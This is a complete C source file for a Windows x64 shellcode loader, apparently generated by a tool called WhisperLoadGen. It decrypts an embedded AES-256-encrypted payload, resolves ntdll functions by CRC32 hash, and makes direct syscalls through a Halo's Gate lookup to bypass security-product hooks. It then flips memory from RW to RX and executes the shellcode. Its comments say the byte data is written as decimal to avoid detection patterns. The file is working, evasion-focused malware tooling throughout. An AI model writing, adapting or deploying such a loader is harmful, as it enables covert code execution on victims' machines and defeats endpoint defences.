/*
 * WhisperLoadGen-generated shellcode loader (x64)
 * AES-256-CBC + CRC32B API hashing + RW->RX (never RWX)
 */

#include <windows.h>
#include <winternl.h>
#include <intrin.h>
#include <stdint.h>
#include <stddef.h>
#include <stdio.h>

#define H_NTDLLDLL 0x84C05E40
#define H_RTLMOVEMEMORY 0x1C0CD35C
#define H_RTLFILLMEMORY 0xEF153911
#define H_NTALLOCATEVIRTUALMEMORY 0xE0762FEB
#define H_NTPROTECTVIRTUALMEMORY 0x5C2D1A97

/* memory protection: RW then flip to RX; never RWX */
#define PAGE_RW 0x04
#define PAGE_RX 0x20

/* byte data emitted as decimal literals to avoid hex protection patterns */

static const unsigned char g_key[32] = {
    109, 66, 245, 234, 36, 194, 197, 230, 142, 202, 61, 10,
    97, 142, 46, 101, 12, 75, 179, 29, 42, 68, 178, 177,
    153, 85, 99, 22, 6, 211, 234, 112
};

static const unsigned char g_iv[16]  = {
    236, 240, 121, 72, 157, 231, 150, 126, 136, 131, 173, 243,
    163, 83, 170, 31
};

static const unsigned char g_enc[]   = {
    37, 1, 0, 0, 230, 50, 149, 119, 94, 210, 90, 153,
    13, 169, 115, 44, 64, 124, 240, 130, 85, 145, 118, 192,
    192, 246, 209, 9, 236, 154, 192, 61, 18, 22, 134, 170,
    49, 79, 104, 139, 99, 169, 3, 95, 77, 33, 163, 158,
    213, 64, 228, 226, 106, 199, 28, 150, 206, 93, 12, 174,
    131, 136, 26, 43, 190, 118, 125, 163, 117, 233, 255, 94,
    34, 31, 178, 22, 206, 227, 6, 186, 149, 59, 62, 165,
    40, 2, 17, 199, 230, 34, 205, 216, 140, 101, 24, 252,
    30, 204, 212, 161, 201, 138, 14, 31, 215, 154, 172, 75,
    145, 21, 228, 137, 61, 150, 116, 26, 212, 22, 250, 173,
    224, 102, 61, 98, 46, 46, 129, 110, 156, 252, 57, 144,
    243, 173, 182, 77, 109, 40, 87, 67, 15, 116, 213, 196,
    24, 42, 71, 123, 126, 44, 239, 19, 121, 229, 185, 65,
    249, 108, 171, 116, 247, 193, 234, 103, 238, 28, 123, 60,
    236, 80, 98, 0, 39, 239, 60, 235, 131, 8, 116, 170,
    120, 37, 48, 190, 47, 229, 90, 188, 227, 1, 225, 83,
    158, 239, 8, 63, 40, 114, 253, 26, 213, 12, 234, 205,
    146, 51, 183, 165, 206, 79, 93, 184, 146, 155, 39, 168,
    100, 3, 174, 160, 250, 170, 251, 168, 209, 160, 76, 231,
    158, 217, 167, 170, 59, 54, 203, 195, 1, 117, 187, 134,
    66, 222, 149, 55, 27, 56, 159, 104, 125, 178, 203, 242,
    9, 234, 183, 129, 247, 133, 210, 24, 224, 110, 23, 13,
    145, 32, 88, 129, 194, 120, 7, 45, 137, 158, 92, 139,
    74, 46, 248, 48, 206, 207, 147, 112, 138, 209, 206, 41,
    165, 19, 146, 180, 145, 182, 69, 42, 137, 144, 240, 119,
    113, 236, 160, 114, 131, 150, 224, 139
};

static void(NTAPI* pRtlMoveMemory)(PVOID, const VOID*, SIZE_T) = NULL;
static void(NTAPI* pRtlFillMemory)(PVOID, SIZE_T, BYTE) = NULL;
static ULONG ssn_NtAllocateVirtualMemory = 0;
static ULONG ssn_NtProtectVirtualMemory = 0;


typedef uint8_t state_t[4][4];
typedef struct { uint8_t RoundKey[240]; uint8_t Iv[16]; } AES_ctx;

static const uint8_t sbox[256]  = {
    99, 124, 119, 123, 242, 107, 111, 197, 48, 1, 103, 43, 254, 215, 171, 118,
    202, 130, 201, 125, 250, 89, 71, 240, 173, 212, 162, 175, 156, 164, 114, 192,
    183, 253, 147, 38, 54, 63, 247, 204, 52, 165, 229, 241, 113, 216, 49, 21,
    4, 199, 35, 195, 24, 150, 5, 154, 7, 18, 128, 226, 235, 39, 178, 117,
    9, 131, 44, 26, 27, 110, 90, 160, 82, 59, 214, 179, 41, 227, 47, 132,
    83, 209, 0, 237, 32, 252, 177, 91, 106, 203, 190, 57, 74, 76, 88, 207,
    208, 239, 170, 251, 67, 77, 51, 133, 69, 249, 2, 127, 80, 60, 159, 168,
    81, 163, 64, 143, 146, 157, 56, 245, 188, 182, 218, 33, 16, 255, 243, 210,
    205, 12, 19, 236, 95, 151, 68, 23, 196, 167, 126, 61, 100, 93, 25, 115,
    96, 129, 79, 220, 34, 42, 144, 136, 70, 238, 184, 20, 222, 94, 11, 219,
    224, 50, 58, 10, 73, 6, 36, 92, 194, 211, 172, 98, 145, 149, 228, 121,
    231, 200, 55, 109, 141, 213, 78, 169, 108, 86, 244, 234, 101, 122, 174, 8,
    186, 120, 37, 46, 28, 166, 180, 198, 232, 221, 116, 31, 75, 189, 139, 138,
    112, 62, 181, 102, 72, 3, 246, 14, 97, 53, 87, 185, 134, 193, 29, 158,
    225, 248, 152, 17, 105, 217, 142, 148, 155, 30, 135, 233, 206, 85, 40, 223,
    140, 161, 137, 13, 191, 230, 66, 104, 65, 153, 45, 15, 176, 84, 187, 22
};
static const uint8_t rsbox[256] = {
    82, 9, 106, 213, 48, 54, 165, 56, 191, 64, 163, 158, 129, 243, 215, 251,
    124, 227, 57, 130, 155, 47, 255, 135, 52, 142, 67, 68, 196, 222, 233, 203,
    84, 123, 148, 50, 166, 194, 35, 61, 238, 76, 149, 11, 66, 250, 195, 78,
    8, 46, 161, 102, 40, 217, 36, 178, 118, 91, 162, 73, 109, 139, 209, 37,
    114, 248, 246, 100, 134, 104, 152, 22, 212, 164, 92, 204, 93, 101, 182, 146,
    108, 112, 72, 80, 253, 237, 185, 218, 94, 21, 70, 87, 167, 141, 157, 132,
    144, 216, 171, 0, 140, 188, 211, 10, 247, 228, 88, 5, 184, 179, 69, 6,
    208, 44, 30, 143, 202, 63, 15, 2, 193, 175, 189, 3, 1, 19, 138, 107,
    58, 145, 17, 65, 79, 103, 220, 234, 151, 242, 207, 206, 240, 180, 230, 115,
    150, 172, 116, 34, 231, 173, 53, 133, 226, 249, 55, 232, 28, 117, 223, 110,
    71, 241, 26, 113, 29, 41, 197, 137, 111, 183, 98, 14, 170, 24, 190, 27,
    252, 86, 62, 75, 198, 210, 121, 32, 154, 219, 192, 254, 120, 205, 90, 244,
    31, 221, 168, 51, 136, 7, 199, 49, 177, 18, 16, 89, 39, 128, 236, 95,
    96, 81, 127, 169, 25, 181, 74, 13, 45, 229, 122, 159, 147, 201, 156, 239,
    160, 224, 59, 77, 174, 42, 245, 176, 200, 235, 187, 60, 131, 83, 153, 97,
    23, 43, 4, 126, 186, 119, 214, 38, 225, 105, 20, 99, 85, 33, 12, 125
};
static const uint8_t Rcon[11]   = {
    141, 1, 2, 4, 8, 16, 32, 64, 128, 27, 54
};

#define getSBoxValue(num) (sbox[(num)])
#define getSBoxInvert(num) (rsbox[(num)])

static uint8_t xtime(uint8_t x) {
    return (uint8_t)((x << 1) ^ (((x >> 7) & 1) * 0x1b));
}

static uint8_t Multiply(uint8_t x, uint8_t y) {
    return (uint8_t)(((y & 1) * x) ^
        ((y >> 1 & 1) * xtime(x)) ^
        ((y >> 2 & 1) * xtime(xtime(x))) ^
        ((y >> 3 & 1) * xtime(xtime(xtime(x)))) ^
        ((y >> 4 & 1) * xtime(xtime(xtime(xtime(x))))));
}

static void KeyExpansion(uint8_t* RoundKey, const uint8_t* Key) {
    unsigned i, j, k;
    uint8_t tempa[4];
    for (i = 0; i < 8; ++i) {
        RoundKey[(i * 4) + 0] = Key[(i * 4) + 0];
        RoundKey[(i * 4) + 1] = Key[(i * 4) + 1];
        RoundKey[(i * 4) + 2] = Key[(i * 4) + 2];
        RoundKey[(i * 4) + 3] = Key[(i * 4) + 3];
    }
    for (i = 8; i < 4 * (14 + 1); ++i) {
        k = (i - 1) * 4;
        tempa[0] = RoundKey[k + 0];
        tempa[1] = RoundKey[k + 1];
        tempa[2] = RoundKey[k + 2];
        tempa[3] = RoundKey[k + 3];
        if (i % 8 == 0) {
            {
                const uint8_t u8tmp = tempa[0];
                tempa[0] = tempa[1];
                tempa[1] = tempa[2];
                tempa[2] = tempa[3];
                tempa[3] = u8tmp;
            }
            tempa[0] = getSBoxValue(tempa[0]);
            tempa[1] = getSBoxValue(tempa[1]);
            tempa[2] = getSBoxValue(tempa[2]);
            tempa[3] = getSBoxValue(tempa[3]);
            tempa[0] = (uint8_t)(tempa[0] ^ Rcon[i / 8]);
        }
        if (i % 8 == 4) {
            tempa[0] = getSBoxValue(tempa[0]);
            tempa[1] = getSBoxValue(tempa[1]);
            tempa[2] = getSBoxValue(tempa[2]);
            tempa[3] = getSBoxValue(tempa[3]);
        }
        j = i * 4;
        k = (i - 8) * 4;
        RoundKey[j + 0] = (uint8_t)(RoundKey[k + 0] ^ tempa[0]);
        RoundKey[j + 1] = (uint8_t)(RoundKey[k + 1] ^ tempa[1]);
        RoundKey[j + 2] = (uint8_t)(RoundKey[k + 2] ^ tempa[2]);
        RoundKey[j + 3] = (uint8_t)(RoundKey[k + 3] ^ tempa[3]);
    }
}

static void AddRoundKey(uint8_t round, state_t* state, const uint8_t* RoundKey) {
    uint8_t i, j;
    for (i = 0; i < 4; ++i)
        for (j = 0; j < 4; ++j)
            (*state)[i][j] ^= RoundKey[(round * 16) + (i * 4) + j];
}

static void InvSubBytes(state_t* state) {
    uint8_t i, j;
    for (i = 0; i < 4; ++i)
        for (j = 0; j < 4; ++j)
            (*state)[j][i] = getSBoxInvert((*state)[j][i]);
}

static void InvShiftRows(state_t* state) {
    uint8_t temp;
    temp = (*state)[3][1];
    (*state)[3][1] = (*state)[2][1];
    (*state)[2][1] = (*state)[1][1];
    (*state)[1][1] = (*state)[0][1];
    (*state)[0][1] = temp;
    temp = (*state)[0][2];
    (*state)[0][2] = (*state)[2][2];
    (*state)[2][2] = temp;
    temp = (*state)[1][2];
    (*state)[1][2] = (*state)[3][2];
    (*state)[3][2] = temp;
    temp = (*state)[0][3];
    (*state)[0][3] = (*state)[1][3];
    (*state)[1][3] = (*state)[2][3];
    (*state)[2][3] = (*state)[3][3];
    (*state)[3][3] = temp;
}

static void InvMixColumns(state_t* state) {
    int i;
    uint8_t a, b, c, d;
    for (i = 0; i < 4; ++i) {
        a = (*state)[i][0];
        b = (*state)[i][1];
        c = (*state)[i][2];
        d = (*state)[i][3];
        (*state)[i][0] = (uint8_t)(Multiply(a, 0x0e) ^ Multiply(b, 0x0b) ^ Multiply(c, 0x0d) ^ Multiply(d, 0x09));
        (*state)[i][1] = (uint8_t)(Multiply(a, 0x09) ^ Multiply(b, 0x0e) ^ Multiply(c, 0x0b) ^ Multiply(d, 0x0d));
        (*state)[i][2] = (uint8_t)(Multiply(a, 0x0d) ^ Multiply(b, 0x09) ^ Multiply(c, 0x0e) ^ Multiply(d, 0x0b));
        (*state)[i][3] = (uint8_t)(Multiply(a, 0x0b) ^ Multiply(b, 0x0d) ^ Multiply(c, 0x09) ^ Multiply(d, 0x0e));
    }
}

static void InvCipher(state_t* state, const uint8_t* RoundKey) {
    uint8_t round = 0;
    AddRoundKey(14, state, RoundKey);
    for (round = 13; round > 0; --round) {
        InvShiftRows(state);
        InvSubBytes(state);
        AddRoundKey(round, state, RoundKey);
        InvMixColumns(state);
    }
    InvShiftRows(state);
    InvSubBytes(state);
    AddRoundKey(0, state, RoundKey);
}

static void XorWithIv(uint8_t* buf, const uint8_t* Iv) {
    uint8_t i;
    for (i = 0; i < 16; ++i)
        buf[i] ^= Iv[i];
}

static void AES_init_ctx_iv(AES_ctx* ctx, const uint8_t* key, const uint8_t* iv) {
    KeyExpansion(ctx->RoundKey, key);
    pRtlMoveMemory(ctx->Iv, iv, 16);
}

static void AES_CBC_decrypt_buffer(AES_ctx* ctx, uint8_t* buf, uint32_t length) {
    uint32_t i;
    uint8_t storeNextIv[16];
    for (i = 0; i < length; i += 16) {
        pRtlMoveMemory(storeNextIv, buf, 16);
        InvCipher((state_t*)buf, ctx->RoundKey);
        XorWithIv(buf, ctx->Iv);
        pRtlMoveMemory(ctx->Iv, storeNextIv, 16);
        buf += 16;
    }
}



static void DecryptPayload(uint8_t* buf, uint32_t len) {
    AES_ctx ctx;
    AES_init_ctx_iv(&ctx, g_key, g_iv);
    AES_CBC_decrypt_buffer(&ctx, buf, len);
}



/* mingw's LDR_DATA_TABLE_ENTRY omits BaseDllName; use the real x64 layout. */
typedef struct _WLD_LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} WLD_LDR_DATA_TABLE_ENTRY, *PWLD_LDR_DATA_TABLE_ENTRY;

static UINT32 HashStringCrc32bA(const char* s) {
    UINT32 crc = 0xFFFFFFFFu;
    while (*s) {
        crc ^= (UINT32)(unsigned char)*s++;
        for (int i = 0; i < 8; i++)
            crc = (crc >> 1) ^ (0xEDB88320u & (0u - (crc & 1u)));
    }
    return crc ^ 0xFFFFFFFFu;
}

static UINT32 HashStringCrc32bWCaseInsensitive(const wchar_t* s) {
    UINT32 crc = 0xFFFFFFFFu;
    while (*s) {
        UINT32 c = (UINT32)*s++;
        if (c >= L'A' && c <= L'Z')
            c += 0x20;
        crc ^= (c & 0xFFu);
        for (int i = 0; i < 8; i++)
            crc = (crc >> 1) ^ (0xEDB88320u & (0u - (crc & 1u)));
    }
    return crc ^ 0xFFFFFFFFu;
}

static PVOID GetNtdllBase(void) {
    PPEB peb = (PPEB)__readgsqword(0x60);
    PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;
    while (entry != head) {
        PWLD_LDR_DATA_TABLE_ENTRY mod = (PWLD_LDR_DATA_TABLE_ENTRY)
            CONTAINING_RECORD(entry, WLD_LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (mod->BaseDllName.Length &&
            HashStringCrc32bWCaseInsensitive(mod->BaseDllName.Buffer) == H_NTDLLDLL)
            return mod->DllBase;
        entry = entry->Flink;
    }
    return NULL;
}

static PVOID ResolveByHash(PVOID hModule, UINT32 nameHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hModule + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hModule + dir->VirtualAddress);
    DWORD* names = (DWORD*)((PBYTE)hModule + exp->AddressOfNames);
    WORD* ordinals = (WORD*)((PBYTE)hModule + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)((PBYTE)hModule + exp->AddressOfFunctions);
    DWORD i;
    for (i = 0; i < exp->NumberOfNames; i++) {
        const char* name = (const char*)((PBYTE)hModule + names[i]);
        if (HashStringCrc32bA(name) == nameHash)
            return (PVOID)((PBYTE)hModule + funcs[ordinals[i]]);
    }
    return NULL;
}



/* global (not static): the naked stub references it by symbol name from asm */
ULONG g_Ssn = 0;

/* Halo's Gate: cap the neighbor walk so a heavily hooked or atypical EAT
 * cannot drift far enough to read an unrelated stub's SSN. */
#define HALOS_GATE_MAX_DISTANCE 500

__attribute__((naked))
static NTSTATUS SyscallStub(void) {
    __asm__ volatile(
        ".intel_syntax noprefix;"
        "mov r10, rcx;"
        "mov eax, dword ptr [rip + g_Ssn];"
        "syscall;"
        "ret;"
        ".att_syntax prefix;"
    );
}

static UINT32 GetSyscallNumber(PVOID hNtdll, UINT32 nameHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hNtdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)hNtdll + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((PBYTE)hNtdll + dir->VirtualAddress);
    DWORD* names = (DWORD*)((PBYTE)hNtdll + exp->AddressOfNames);
    WORD* ordinals = (WORD*)((PBYTE)hNtdll + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)((PBYTE)hNtdll + exp->AddressOfFunctions);
    int targetIndex = -1;
    DWORD i;
    for (i = 0; i < exp->NumberOfNames; i++) {
        if (HashStringCrc32bA((const char*)((PBYTE)hNtdll + names[i])) == nameHash) {
            targetIndex = (int)i;
            break;
        }
    }
    if (targetIndex < 0)
        return 0;
    {
        PBYTE target = (PBYTE)hNtdll + funcs[ordinals[targetIndex]];
        if (target[0] == 0x4C && target[1] == 0x8B && target[2] == 0xD1 && target[3] == 0xB8)
            return *(UINT32*)(target + 4);
    }
    {
        int j;
        for (j = targetIndex - 1; j >= 0 && (targetIndex - j) <= HALOS_GATE_MAX_DISTANCE; j--) {
            PBYTE a = (PBYTE)hNtdll + funcs[ordinals[j]];
            if (a[0] == 0x4C && a[1] == 0x8B && a[2] == 0xD1 && a[3] == 0xB8)
                return *(UINT32*)(a + 4) - (j - targetIndex);
        }
        for (j = targetIndex + 1; j < (int)exp->NumberOfNames && (j - targetIndex) <= HALOS_GATE_MAX_DISTANCE; j++) {
            PBYTE a = (PBYTE)hNtdll + funcs[ordinals[j]];
            if (a[0] == 0x4C && a[1] == 0x8B && a[2] == 0xD1 && a[3] == 0xB8)
                return *(UINT32*)(a + 4) - (j - targetIndex);
        }
    }
    return 0;
}


#define INVOKE_NT(cast, ssnvar, ...) (g_Ssn = (ssnvar), (cast SyscallStub)(__VA_ARGS__))


static PVOID StagePayload(SIZE_T* outLen) {
    SIZE_T plainLen = *(PUINT32)g_enc;
    SIZE_T cipherLen = sizeof(g_enc) - 4;
    PVOID buf = NULL;
    SIZE_T bufSize = cipherLen;
    if (!NT_SUCCESS(INVOKE_NT((NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG)), ssn_NtAllocateVirtualMemory, (HANDLE)-1, &buf, 0, &bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_RW)))
        return NULL;
    pRtlMoveMemory(buf, g_enc + 4, cipherLen);
    DecryptPayload((uint8_t*)buf, (uint32_t)cipherLen);
    pRtlFillMemory((PBYTE)buf + plainLen, cipherLen - plainLen, 0);
    *outLen = plainLen;
    return buf;
}


static int SelfInject(void) {
    SIZE_T plainLen = 0;
    PVOID code = StagePayload(&plainLen);
    if (!code)
        return 1;
    {
        SIZE_T codeSize = plainLen;
        ULONG oldProtect = 0;
        if (!NT_SUCCESS(INVOKE_NT((NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG)), ssn_NtProtectVirtualMemory, (HANDLE)-1, &code, &codeSize, PAGE_RX, &oldProtect)))
            return 1;
    }
    ((void(*)())code)();
    return 0;
}


int Run(void) {
    PVOID hNtdll = GetNtdllBase();
    if (!hNtdll)
        return 1;
    pRtlMoveMemory = (void(NTAPI*)(PVOID, const VOID*, SIZE_T))ResolveByHash(hNtdll, H_RTLMOVEMEMORY);
    pRtlFillMemory = (void(NTAPI*)(PVOID, SIZE_T, BYTE))ResolveByHash(hNtdll, H_RTLFILLMEMORY);
    if (!pRtlMoveMemory || !pRtlFillMemory)
        return 1;
    ssn_NtAllocateVirtualMemory = GetSyscallNumber(hNtdll, H_NTALLOCATEVIRTUALMEMORY);
    if (!ssn_NtAllocateVirtualMemory) return 1;
    ssn_NtProtectVirtualMemory = GetSyscallNumber(hNtdll, H_NTPROTECTVIRTUALMEMORY);
    if (!ssn_NtProtectVirtualMemory) return 1;

    return SelfInject();
}

int main(void) {
    return Run();
}
